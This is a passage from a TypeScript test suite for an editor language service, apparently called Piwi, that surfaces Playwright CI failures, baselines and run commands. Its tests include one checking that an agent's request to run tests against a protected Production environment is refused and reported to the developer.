    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopDesktop = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DESKTOP_CONFIG: desktopFile },
      debounceMs: 10,
    });
    const desktopClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    desktopClient.listen();
    try {
      await desktopClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await desktopClient.sendNotification('initialized', {});
      await waitFor(async () => {
        const s = (await desktopClient.sendRequest('piwi/status')) as StatusResult;
        return s.contexts[0]?.source === 'desktop' ? s : undefined;
      });
      expect(((await desktopClient.sendRequest('piwi/mcp')) as McpServersResult).servers).toEqual([]);
    } finally {
      fs.rmSync(desktopFile, { force: true });
      stopDesktop();
      desktopClient.dispose();
      await new Promise<void>((resolve) => impostor.close(() => resolve()));
    }
  });
});

describe('an agent’s run against a protected environment', () => {
  test('is refused, with a notice where the person watches', async () => {
    const production = {
      id: 5,
      key: 'production',
      name: 'Production',
      protected: true,
      requiredTags: ['@smoke'],
      envFile: null,
    };
    environmentRunVariables.set(5, { runVariables: [], environment: production });
    const other = await runService(
      dir,
      false,
      { env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' } },
      {
        agents: { enabled: true },
        startsRuns: true,
        credentials: { environments: { [dir]: { id: 5, name: 'Production', serverUrl: url, projectId: 7 } } },
      },
    );
    const started: unknown[] = [];
    other.client.onRequest('piwi/startRun', (params: unknown) => {
      started.push(params);
      return { ok: true, message: 'Test Editor runs it.' };
    });
    try {
      const named = await waitFor(() => other.published.find((file) => file?.agents) ?? undefined);
      await waitFor(async () => {
        const status = (await other.client.sendRequest('piwi/status')) as StatusResult;
        return status.contexts[0]?.connected ? true : undefined;
      });
      const answer = await fetch(named.agents!.url, {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: `Bearer ${named.agents!.token}` },
        body: JSON.stringify({
          jsonrpc: '2.0',
          id: 1,
          method: 'tools/call',
          params: { name: 'run_start', arguments: { file: 'tests/checkout.spec.ts', agent: 'Claude Code' } },
        }),
      });
      const body = (await answer.json()) as { result: { content: Array<{ text: string }> } };
      expect(JSON.parse(body.result.content[0]!.text)).toEqual({
        ok: false,
        message:
          'The runs of this folder are for Production, a protected environment: Piwi starts none there for an agent. Ask the developer to run it, or to choose another environment.',
      });
      expect(started).toEqual([]);
      await waitFor(() =>
        other.notices.find((notice) =>
          notice.message.startsWith('Claude Code asked for a run of tests/checkout.spec.ts.'),
        ),
      );
    } finally {
      other.stop();
      environmentRunVariables.clear();
    }
  });
});

describe('a chosen environment', () => {
  const kept = (id: number, name: string, serverUrl = url) => ({ id, name, serverUrl, projectId: 7 });

  test('on Windows, starts a protected run with the project’s Playwright CLI and node, never through a .cmd', async () => {
    const production = environmentRecord(5, 'production', 'Production', { protected: true, requiredTags: ['@smoke'] });
    environmentRunVariables.set(5, { runVariables: [], environment: environmentForRun(production) });
    const playwright = path.join(dir, 'node_modules', '@playwright', 'test');
    fs.mkdirSync(playwright, { recursive: true });
    fs.writeFileSync(path.join(playwright, 'package.json'), '{"name":"@playwright/test"}');
    fs.writeFileSync(path.join(playwright, 'cli.js'), '');
    const other = await runService(
      dir,
      false,
      {
        env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
        platform: 'win32',
      },
      { credentials: { environments: { [dir]: kept(5, 'Production') } } },
    );
    other.client.onRequest('window/showMessageRequest', () => ({ title: 'Run against Production' }));
    try {
      await waitFor(async () => {
        const status = (await other.client.sendRequest('piwi/status')) as StatusResult;
        return status.contexts[0]?.connected ? true : undefined;
      });
      const command = (await other.client.sendRequest('piwi/runArgs', {
        uri: pathToFileURL(path.join(dir, 'tests/checkout.spec.ts')).href,
        testIds: [1],
      })) as RunCommand;
      const cli = fs.realpathSync.native(path.join(playwright, 'cli.js')).replaceAll('\\', '/');
      expect(command.command).toBe(
        `node "${cli}" test tests/checkout.spec.ts:3 --grep-invert "${requiredTagsGrepInvert(['@smoke'])}"`,
      );
      expect(command).toMatchObject({ protected: true, env: { PIWI_ENVIRONMENT: 'production' } });
    } finally {
      other.stop();
      fs.rmSync(path.join(dir, 'node_modules'), { recursive: true, force: true });
      environmentRunVariables.clear();
    }
  });

  test('of an instance that cannot be read runs nothing, says so, and can be set to None', async () => {
    const other = await runService(
      dir,
      false,
      {
        env: {
          PIWI_DASHBOARD_URL: 'http://127.0.0.1:9',
          PIWI_PROJECT_NAME: 'Acme Mugs',
          PIWI_DESKTOP_CONFIG: '/nonexistent',
        },
      },
      { credentials: { environments: { [dir]: kept(4, 'Staging', 'http://127.0.0.1:9') } } },
    );
    try {
      const environment = await waitFor(async () => {
        const status = (await other.client.sendRequest('piwi/status')) as StatusResult;
        return status.contexts[0]?.problemKind === 'unreachable' ? status.contexts[0].environment : undefined;
      });
      expect(environment).toMatchObject({ id: 4, text: 'Staging' });
      expect(environment!.tooltip).toMatch(/^Piwi cannot read the instance or the project \(Could not reach /);
      const runArgs = () =>
        other.client.sendRequest('piwi/runArgs', {
          uri: pathToFileURL(path.join(dir, 'tests/checkout.spec.ts')).href,
          testIds: [],
          locations: ['tests/checkout.spec.ts:3'],
        }) as Promise<RunCommand | null>;
      expect(await runArgs()).toBeNull();
      expect(other.notices[other.notices.length - 1]?.message).toMatch(
        /^Piwi runs nothing for Staging while it cannot read the instance or the project \(.*\): Piwi: Choose environment… can choose None, to run without one\.$/,
      );
      // None is offered and taken, whatever the instance answers.
      const choices = (await other.client.sendRequest('piwi/environments', { root: dir })) as EnvironmentsResult;
      expect(choices.items.map((item) => item.label)).toEqual(['None']);
      expect(await other.client.sendRequest('piwi/setEnvironment', { root: dir })).toEqual({ kept: null });
      expect(await runArgs()).not.toBeNull();
    } finally {
      other.stop();
    }
  });

  test('of another instance does not apply to this one', async () => {
    const other = await runService(
      dir,
      false,
      { env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' } },
      { credentials: { environments: { [dir]: kept(5, 'Production', 'http://127.0.0.1:9') } } },
    );
    try {
      await waitFor(async () => {
        const status = (await other.client.sendRequest('piwi/status')) as StatusResult;
        return status.contexts[0]?.connected ? true : undefined;
      });
      const command = (await other.client.sendRequest('piwi/runArgs', {
        uri: pathToFileURL(path.join(dir, 'tests/checkout.spec.ts')).href,
        testIds: [1],
      })) as RunCommand;
      expect(command.env?.PIWI_ENVIRONMENT).toBeUndefined();
      expect(command.protected).toBeUndefined();
    } finally {
      other.stop();
    }
  });
});

describe('Piwi’s MCP server for the agent', () => {
  test('carries the connection’s key, or none for the agent to sign in through the instance', async () => {
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopAgent = startServer(createConnection(toServer, toClient), {
      env: {
        PIWI_DASHBOARD_URL: url,
        PIWI_PROJECT_NAME: 'Acme Mugs',
        PIWI_API_KEY: 'pd_agent',
        PIWI_DESKTOP_CONFIG: '/nonexistent',
      },
      debounceMs: 10,
    });
    const agentClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    agentClient.listen();
    try {
      await agentClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await agentClient.sendNotification('initialized', {});
      const servers = () => agentClient.sendRequest('piwi/mcp') as Promise<McpServersResult>;
      const keyed = await waitFor(async () => {
        const mcp = await servers();
        return mcp.servers.length ? mcp : undefined;
      });
      expect(keyed.servers).toEqual([
        {
          label: `Piwi (${new URL(url).host})`,
          url: `${url}/mcp`,
          headers: { Authorization: 'Bearer pd_agent' },
          authorization: 'key',
        },
      ]);

      await agentClient.sendNotification('piwi/setCredentials', { mcpAuthorization: 'sign-in' });
      expect((await servers()).servers).toEqual([
        { label: `Piwi (${new URL(url).host})`, url: `${url}/mcp`, headers: {}, authorization: 'sign-in' },
      ]);

      await agentClient.sendNotification('piwi/setCredentials', {});
      expect((await servers()).servers[0]).toMatchObject({ authorization: 'key' });
    } finally {
      stopAgent();
      agentClient.dispose();
    }
  });
});

describe('the folder a command runs in', () => {
  test('is the config folder as the file system spells it, whatever spelling the editor gave', async () => {
    // A link stands for another spelling of the same folder, as `c:\…` for `C:\…` on Windows.
    const linked = path.join(os.tmpdir(), `piwi-linked-${process.pid}`);
    fs.rmSync(linked, { force: true });
    fs.symlinkSync(dir, linked, 'dir');
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopLinked = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
    });
    const linkedClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    linkedClient.listen();
    try {
      await linkedClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(linked).href, name: 'shop' }],
      });
      await linkedClient.sendNotification('initialized', {});
      await waitFor(async () => {
        const s = (await linkedClient.sendRequest('piwi/status')) as StatusResult;
        return s.contexts[0]?.connected ? s : undefined;
      });
      const spec = pathToFileURL(path.join(linked, 'tests/checkout.spec.ts')).href;
      const command = (await linkedClient.sendRequest('piwi/runArgs', {
        uri: spec,
        testIds: [1],
        breakpoints: [{ uri: spec, line: 2 }],
      })) as RunCommand;
      expect(command.cwd).toBe(fs.realpathSync.native(dir));
      expect(command.env).toMatchObject({ PIWI_PAUSE_AT: 'tests/checkout.spec.ts:3' });

      // A test of that run, paused, names its file as the run's folder spells it: the editor hears its own spelling.
      const channel = parseRecordChannel(command.env?.PIWI_RECORD_CHANNEL)!;
      const requested = new Promise<RecordRequested>((resolve) => {
        const listener = linkedClient.onNotification('piwi/recordRequested', (params: RecordRequested) => {
          listener.dispose();
          resolve(params);
        });
      });
      const socket = net.connect(channel.path);
      socket.write(
        `${JSON.stringify({
          type: 'attach',
          token: channel.token,
          file: path.join(fs.realpathSync.native(dir), 'tests/checkout.spec.ts'),
          line: 3,
          reason: 'breakpoint',
          testIdAttribute: null,
          baseURL: null,
        })}\n`,
      );
      expect((await requested).uri).toBe(spec);
      socket.destroy();
    } finally {
      stopLinked();
      linkedClient.dispose();
      fs.rmSync(linked, { force: true });
    }
  });
});

describe('the baseline chosen in the editor', () => {
  let baselineClient: MessageConnection;
  let stopBaseline: () => void;
  const baselinePublished = new Map<string, Array<{ message: string }>>();

  /** The status once its baseline reads `label`. */
  const statusWith = (label: string) =>
    waitFor(async () => {
      const s = (await baselineClient.sendRequest('piwi/runStatus')) as RunStatusResult;
      return s.contexts[0]?.baseline?.label === label ? s.contexts[0] : undefined;
    });

  /** Choose a baseline, and the status once it reads `label`, with the queries read meanwhile. */
  const choose = async (choice: unknown, label: string) => {
    const from = baselineReads.length;
    await baselineClient.sendNotification('piwi/setBaseline', { root: dir, choice });
    const status = await statusWith(label);
    return { status, reads: baselineReads.slice(from).map((q) => Object.fromEntries(q)) };
  };

  beforeAll(async () => {
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    stopBaseline = startServer(createConnection(toServer, toClient), {
      env: {
        PIWI_DASHBOARD_URL: url,
        PIWI_PROJECT_NAME: 'Acme Mugs',
        PIWI_API_KEY: BASELINE_KEY,
        PIWI_DESKTOP_CONFIG: '/nonexistent',
      },
      debounceMs: 10,
      runPollMs: 60 * 60_000,
    });
    baselineClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    baselineClient.onNotification('textDocument/publishDiagnostics', (p: { uri: string; diagnostics: [] }) => {
      baselinePublished.set(p.uri, p.diagnostics);
    });
    baselineClient.listen();
    // A service started again: the client sends the choice it keeps with the credentials.
    await baselineClient.sendRequest('initialize', {
      processId: null,
      rootUri: null,
      capabilities: {},
      workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      initializationOptions: { credentials: { baselines: { [dir]: { kind: 'run', runId: 118 } } } },
    });
    await baselineClient.sendNotification('initialized', {});
  });

  afterAll(() => {
    stopBaseline?.();
    baselineClient?.dispose();
  });

  test('a run chosen by its id, kept by the client, is read from the start, with the branches to choose from', async () => {
    const status = await statusWith('CI run #118 on feature/x');
    expect(status).toMatchObject({
      branch: 'feature/x',
      run: { id: 118 },
      baseline: { choice: { kind: 'run', runId: 118 } },
      branches: ['main', 'feature/x'],
    });
    const failures = (await baselineClient.sendRequest('piwi/failures')) as FailuresResult;
    expect(failures.items.map((f) => f.executionId)).toEqual([1180]);
    expect(failures.baseline).toEqual({ choice: { kind: 'run', runId: 118 }, label: 'CI run #118 on feature/x' });
  });

  test('a run on a developer’s machine chosen as the baseline lists its failures as local ones', async () => {
    await choose({ kind: 'run', runId: 119 }, 'local run #119 on main');
    const failures = (await baselineClient.sendRequest('piwi/failures')) as FailuresResult;
    expect(failures.items).toMatchObject([{ executionId: 1190, runId: 119, source: 'local' }]);
    const onPage = await waitFor(() =>
      baselinePublished.get(uri('tests/pages/checkout.page.ts'))?.find((d) => d.message.includes('#119')),
    );
    expect(onPage.message).toBe(
      "Local failure: locator('.cart-row').nth(2) was not found (removes a row, local run #119)",
    );
    const hover = (await baselineClient.sendRequest('textDocument/hover', {
      textDocument: { uri: uri('tests/pages/checkout.page.ts') },
      position: { line: 4, character: 30 },
    })) as { contents: { value: string } };
    expect(hover.contents.value).toContain(`[Open in dashboard](${url}/test-run-cases/1190)`);
  });

  test('the ladder reads the checked-out branch, as without a choice', async () => {
    const { status, reads } = await choose({ kind: 'ladder' }, 'CI run #41 on main');
    expect(status).toMatchObject({ branch: 'main', checkedOut: 'main', run: { id: 41 } });
    expect(reads).toEqual([{ branch: 'main', overlays: '1' }]);
  });

  test('a branch reads its latest run, and one with no run says so and reads nothing else', async () => {
    const chosen = await choose({ kind: 'branch', branch: 'feature/x' }, 'CI run #120 on feature/x');
    expect(chosen.status).toMatchObject({ branch: 'feature/x', checkedOut: 'main', run: { id: 120 }, failures: 0 });
    expect(chosen.reads).toEqual([{ branch: 'feature/x', overlays: '1' }]);

    const none = await choose({ kind: 'branch', branch: 'release' }, 'release (no run)');
    expect(none.status).toMatchObject({ branch: 'release', run: null, failures: 0 });
    expect(none.reads).toEqual([{ branch: 'release', overlays: '1' }]);
  });

  test('a run the instance does not hold says so', async () => {
    const { status, reads } = await choose({ kind: 'run', runId: 999 }, 'run #999 (no run)');
    expect(status).toMatchObject({ run: null, failures: 0 });
    expect(reads).toEqual([{ overlays: '1', run: '999' }]);
  });

  test("a developer's own runs only: the overlays alone, as local failures, with no baseline", async () => {
    const { status, reads } = await choose({ kind: 'local' }, 'your local runs only');
    expect(status).toMatchObject({ branch: 'main', run: null, failures: 1, overlays: 1 });
    expect(reads).toEqual([{ branch: 'main', overlays: '1', origin: 'local' }]);
    const failures = (await baselineClient.sendRequest('piwi/failures')) as FailuresResult;
    expect(failures.run).toBeNull();
    expect(failures.overlays?.map((o) => o.id)).toEqual([60]);
    expect(failures.items).toMatchObject([{ executionId: 600, runId: 60, source: 'local', isNew: true }]);
    expect(failures.baseline?.label).toBe('your local runs only');
  });

  test('the choice survives credentials that carry it, and credentials that name none bring the ladder back', async () => {
    await choose({ kind: 'branch', branch: 'feature/x' }, 'CI run #120 on feature/x');
    const from = baselineReads.length;
    await baselineClient.sendNotification('piwi/setCredentials', {
      baselines: { [dir]: { kind: 'branch', branch: 'feature/x' } },
    });
    await waitFor(() => (baselineReads.length > from ? true : undefined));
    expect((await statusWith('CI run #120 on feature/x')).run?.id).toBe(120);
    expect(baselineReads.slice(from).map((q) => q.get('branch'))).toEqual(['feature/x']);

    await baselineClient.sendNotification('piwi/setCredentials', {});
    await waitFor(() => (baselineReads.length > from + 1 ? true : undefined));
    expect((await statusWith('CI run #120 on feature/x')).baseline?.choice).toEqual({
      kind: 'branch',
      branch: 'feature/x',
    });

    await baselineClient.sendNotification('piwi/setCredentials', { baselines: {} });
    expect((await statusWith('CI run #41 on main')).baseline?.choice).toEqual({ kind: 'ladder' });
  });
});

describe('an instance slow to answer the indexes', () => {
  let slowClient: MessageConnection;
  let stopSlow: () => void;
  const slowPublished = new Map<string, Array<{ message: string; code?: string }>>();
  const selectionsOf = async () =>
    ((await slowClient.sendRequest('piwi/selections', { uri: uri('tests/checkout.spec.ts') })) as { items: unknown[] })
      .items;

  beforeAll(async () => {
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    stopSlow = startServer(createConnection(toServer, toClient), {
      env: {
        PIWI_DASHBOARD_URL: url,
        PIWI_PROJECT_NAME: 'Acme Mugs',
        PIWI_API_KEY: SLOW_KEY,
        PIWI_DESKTOP_CONFIG: '/nonexistent',
      },
      debounceMs: 10,
      runPollMs: 60 * 60_000,
    });
    slowClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    slowClient.onNotification('textDocument/publishDiagnostics', (p: { uri: string; diagnostics: [] }) => {
      slowPublished.set(p.uri, p.diagnostics);
    });
    slowClient.listen();
    await slowClient.sendRequest('initialize', {
      processId: null,
      rootUri: null,
      capabilities: {},
      workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
    });
    await slowClient.sendNotification('initialized', {});
  });

  afterAll(() => {
    releaseSlow?.();
    stopSlow?.();
    slowClient?.dispose();
  });

  test('the latest run’s failures show while the indexes read after it are still on their way', async () => {
    const failure = await waitFor(() =>
      [...slowPublished.values()].flat().find((d) => d.code === 'ci-failure' && d.message.includes('#41')),
    );
    expect(failure.message).toBe("locator('.cart-row').nth(2) was not found (removes a row, run #41)");
    // The flake-lab and selections reads are still held.
    await waitFor(() => (slowHeld >= 2 ? true : undefined));
    expect(releaseSlow).not.toBeNull();
    const status = (await slowClient.sendRequest('piwi/status')) as StatusResult;
    expect(status.contexts[0]).toMatchObject({ connected: true, projectName: 'Acme Mugs', problem: null });
    expect(await selectionsOf()).toEqual([]);
  });

  test('an instance that neither resolves the selections together nor lists search values is read as before', async () => {
    releaseSlow!();
    releaseSlow = null;
    const items = await waitFor(async () => {
      const listed = await selectionsOf();
      return listed.length ? listed : undefined;
    });
    expect(items).toEqual([
      { key: 'smoke', name: 'Smoke', count: 1, includesFile: true },
      { key: 'failed', name: 'failed', count: 1, includesFile: false },
    ]);
    const text =
      "import { test } from '@playwright/test';\n\ntest('pays', { tag: ['@sm'] }, async ({ page }) => {});\n";
    await slowClient.sendNotification('textDocument/didOpen', {
      textDocument: { uri: uri('tests/checkout.spec.ts'), languageId: 'typescript', version: 1, text },
    });
    const tags = (await slowClient.sendRequest('textDocument/completion', {
      textDocument: { uri: uri('tests/checkout.spec.ts') },
      position: { line: 2, character: text.split('\n')[2]!.indexOf("'@sm'") + 4 },
    })) as Array<{ label: string }>;
    expect(tags.map((i) => i.label)).toEqual(['@checkout', '@smoke']);
  });
});

describe('a branch with no run yet', () => {
  test('shows the default branch’s latest run, and says which branch it is', async () => {
    const other = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'piwi-editor-branch-')));
    fs.cpSync(dir, other, { recursive: true, filter: (src) => !src.split(path.sep).includes('.git') });
    const git = (...args: string[]) =>
      execFileSync('git', ['-c', 'user.email=t@example.com', '-c', 'user.name=t', ...args], {
        cwd: other,
        stdio: 'ignore',
      });
    git('init', '-q', '-b', 'feature/new-cart');
    git('add', '.');
    git('commit', '-q', '-m', 'init');
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopBranch = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
    });
    const branchClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    const published = new Map<string, Array<{ message: string; severity?: number }>>();
    branchClient.onNotification('textDocument/publishDiagnostics', (p: { uri: string; diagnostics: [] }) => {
      published.set(p.uri, p.diagnostics);
    });
    branchClient.listen();
    try {
      await branchClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(other).href, name: 'shop' }],
      });
      await branchClient.sendNotification('initialized', {});
      const status = await waitFor(async () => {
        const s = (await branchClient.sendRequest('piwi/runStatus')) as RunStatusResult;
        return s.contexts[0]?.run ? s : undefined;
      });
      expect(status.contexts[0]).toMatchObject({ branch: 'main', checkedOut: 'feature/new-cart', run: { id: 41 } });
      const page = pathToFileURL(path.join(other, 'tests/pages/checkout.page.ts')).href;
      const onPage = await waitFor(() => published.get(page));
      expect(onPage[0]?.message).toContain('run #41 on main');
      // A test's line says which branch its failure was read on.
      const rows = pathToFileURL(path.join(other, 'tests/rows.spec.ts')).href;
      await branchClient.sendNotification('textDocument/didOpen', {
        textDocument: { uri: rows, languageId: 'typescript', version: 1, text: FAILING_SPEC },
      });
      const spec = (await branchClient.sendRequest('piwi/fileSummary', { uri: rows })) as FileSummary;
      expect(spec.lines.find((l) => l.status === 'failed')?.title).toMatch(/^failing in run #41 on main · /);
      // Another branch's failure is a warning at most, and an information when the setting says so.
      expect(onPage[0]?.severity).toBe(2);
      const severityAfter = async (failureSeverity: string, severity: number) => {
        await branchClient.sendNotification('piwi/setCredentials', { failureSeverity });
        await waitFor(() => (published.get(page)?.[0]?.severity === severity ? true : undefined));
      };
      await severityAfter('information', 3);
      await severityAfter('error', 2);
    } finally {
      stopBranch();
      branchClient.dispose();
      fs.rmSync(other, { recursive: true, force: true });
    }
  });
});

describe('the severity of a failure', () => {
  test('follows the setting, and off publishes no diagnostic while the failure is still listed and drawn', async () => {
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopSeverity = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
    });
    const severityClient = createMessageConnection(
      new StreamMessageReader(toClient),
      new StreamMessageWriter(toServer),
    );
    const published = new Map<string, Array<{ code?: string; severity?: number }>>();
    severityClient.onNotification('textDocument/publishDiagnostics', (p: { uri: string; diagnostics: [] }) => {
      published.set(p.uri, p.diagnostics);
    });
    severityClient.listen();
    const page = uri('tests/pages/checkout.page.ts');
    const failure = () => published.get(page)?.find((d) => d.code === 'ci-failure');
    try {
      await severityClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
        initializationOptions: { credentials: { failureSeverity: 'warning' } },
      });
      await severityClient.sendNotification('initialized', {});
      expect((await waitFor(failure)).severity).toBe(2);

      await severityClient.sendNotification('piwi/setCredentials', { failureSeverity: 'off' });
      await waitFor(() => (published.has(page) && !failure() ? true : undefined));
      const listed = (await severityClient.sendRequest('piwi/failures', null)) as FailuresResult;
      expect(listed.items.map((i) => i.title)).toEqual(['removes a row']);
      const spec = (await severityClient.sendRequest('piwi/fileSummary', {
        uri: uri('tests/rows.spec.ts'),
      })) as FileSummary;
      expect(spec.lines.find((l) => l.line === 3)).toMatchObject({ status: 'failed', failure: { line: 6 } });
      // With no diagnostic to say it, the line above the failing line and the hover say why the test failed.
      expect(spec.lines.map((l) => l.title)).toContain("✗ Failed here · locator('.cart-row').nth(2) was not found");
      const hover = (await severityClient.sendRequest('textDocument/hover', {
        textDocument: { uri: page },
        position: { line: 4, character: 30 },
      })) as { contents: { value: string } };
      expect(hover.contents.value).toContain("locator('.cart-row').nth(2) was not found");

      // Credentials without the setting: an error, as for a run on the checked-out branch.
      await severityClient.sendNotification('piwi/setCredentials', {});
      await waitFor(() => (failure()?.severity === 1 ? true : undefined));

      // The lines above the code and the brittle locators' warnings follow the person's choices.
      const brittle = () => published.get(page)?.some((d) => d.code === 'brittle');
      await severityClient.sendNotification('textDocument/didOpen', {
        textDocument: { uri: page, languageId: 'typescript', version: 1, text: PAGE_OBJECT },
      });
      await waitFor(() => (brittle() ? true : undefined));
      const summary = () =>
        severityClient.sendRequest('piwi/fileSummary', { uri: uri('tests/rows.spec.ts') }) as Promise<FileSummary>;
      const all = await summary();
      expect(all.file).not.toBeNull();
      await severityClient.sendNotification('piwi/setCredentials', { codeLens: 'problems', locatorWarnings: false });
      await waitFor(() => (published.has(page) && !brittle() && failure() ? true : undefined));
      const problems = await summary();
      expect(problems.file).toBeNull();
      expect(problems.lines.filter((l) => l.status === undefined).map((l) => l.title)).toEqual([
        "✗ Failed here · locator('.cart-row').nth(2) was not found",
        'Run with Piwi',
      ]);
      expect(problems.lines.filter((l) => l.status === 'failed')).toHaveLength(1);
      await severityClient.sendNotification('piwi/setCredentials', { codeLens: 'off' });
      await waitFor(async () => ((await summary()).lines.every((l) => l.status !== undefined) ? true : undefined));
      expect((await summary()).lines.map((l) => l.status)).toEqual(['failed']);
    } finally {
      stopSeverity();
      severityClient.dispose();
    }
  });
});

describe('a file whose URI the client spells otherwise', () => {
  test('gets its analysis and its failures in one set, under the URI the client sent while it is open', async () => {
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopSpelled = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
    });
    const spelledClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    // An editor keeps one set per file, whichever form of its URI the set came under, as VS Code and JetBrains do.
    const held = new Map<string, Array<{ code?: string; severity?: number }>>();
    const sent = new Map<string, Array<{ code?: string }>>();
    spelledClient.onNotification('textDocument/publishDiagnostics', (p: { uri: string; diagnostics: [] }) => {
      held.set(fileURLToPath(p.uri), p.diagnostics);
      sent.set(p.uri, p.diagnostics);
    });
    spelledClient.listen();
    const page = uri('tests/pages/checkout.page.ts');
    // As VS Code spells a Windows path (`file:///c%3A/…`): another form of the same file.
    const spelled = page.replace('/checkout.page.ts', '/%63heckout.page.ts');
    const onPage = () => held.get(fileURLToPath(page)) ?? [];
    const has = (code: string) => onPage().some((d) => d.code === code);
    try {
      await spelledClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await spelledClient.sendNotification('initialized', {});
      await waitFor(() => (has('ci-failure') ? true : undefined));

      await spelledClient.sendNotification('textDocument/didOpen', {
        textDocument: { uri: spelled, languageId: 'typescript', version: 1, text: PAGE_OBJECT },
      });
      await waitFor(() => (has('brittle') && has('ci-failure') ? true : undefined));
      expect(sent.get(page)).toEqual([]);
      expect(sent.get(spelled)?.map((d) => d.code)).toEqual(expect.arrayContaining(['brittle', 'ci-failure']));

      // The failures sent again keep the analysis beside them.
      await spelledClient.sendNotification('piwi/setCredentials', { failureSeverity: 'warning' });
      await waitFor(() => (onPage().find((d) => d.code === 'ci-failure')?.severity === 2 ? true : undefined));
      expect(has('brittle')).toBe(true);

      // Closed, the file keeps its failures under the form the service writes.
      await spelledClient.sendNotification('textDocument/didClose', { textDocument: { uri: spelled } });
      await waitFor(() => (!has('brittle') && has('ci-failure') ? true : undefined));
      expect(sent.get(spelled)).toEqual([]);
      expect(sent.get(page)?.map((d) => d.code)).toEqual(['ci-failure']);
    } finally {
      stopSpelled();
      spelledClient.dispose();
    }
  });
});

describe('a checkout or a commit', () => {
  test('is read within seconds: the latest run and the locators a change breaks follow the new HEAD', async () => {
    const other = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'piwi-editor-head-')));
    fs.cpSync(dir, other, { recursive: true, filter: (src) => !src.split(path.sep).includes('.git') });
    const git = (...args: string[]) =>
      execFileSync('git', ['-c', 'user.email=t@example.com', '-c', 'user.name=t', ...args], {
        cwd: other,
        stdio: 'ignore',
      });
    git('init', '-q', '-b', 'main');
    git('add', '.');
    git('commit', '-q', '-m', 'init');
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopHead = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
      // Neither within the test: what the service reads again, it reads when HEAD moves.
      refreshMs: 60 * 60_000,
      runPollMs: 60 * 60_000,
      gitWatchMs: 20,
    });
    const headClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    const statuses: RunStatusResult[] = [];
    const published = new Map<string, Array<{ message: string; code?: string }>>();
    headClient.onNotification('piwi/runStatusChanged', (p: RunStatusResult) => {
      statuses.push(p);
    });
    headClient.onNotification('textDocument/publishDiagnostics', (p: { uri: string; diagnostics: [] }) => {
      published.set(p.uri, p.diagnostics);
    });
    headClient.listen();
    const component = pathToFileURL(path.join(other, 'src/components/CheckoutButton.vue')).href;
    try {
      await headClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(other).href, name: 'shop' }],
      });
      await headClient.sendNotification('initialized', {});
      await waitFor(async () => {
        const s = (await headClient.sendRequest('piwi/status')) as StatusResult;
        return s.contexts[0]?.connected && s.contexts[0].reachedFiles > 0 ? true : undefined;
      });
      const first = await waitFor(async () => {
        const s = (await headClient.sendRequest('piwi/runStatus')) as RunStatusResult;
        return s.contexts[0]?.run ? s : undefined;
      });
      expect(first.contexts[0]).toMatchObject({ branch: 'main', checkedOut: 'main', run: { id: 41 } });

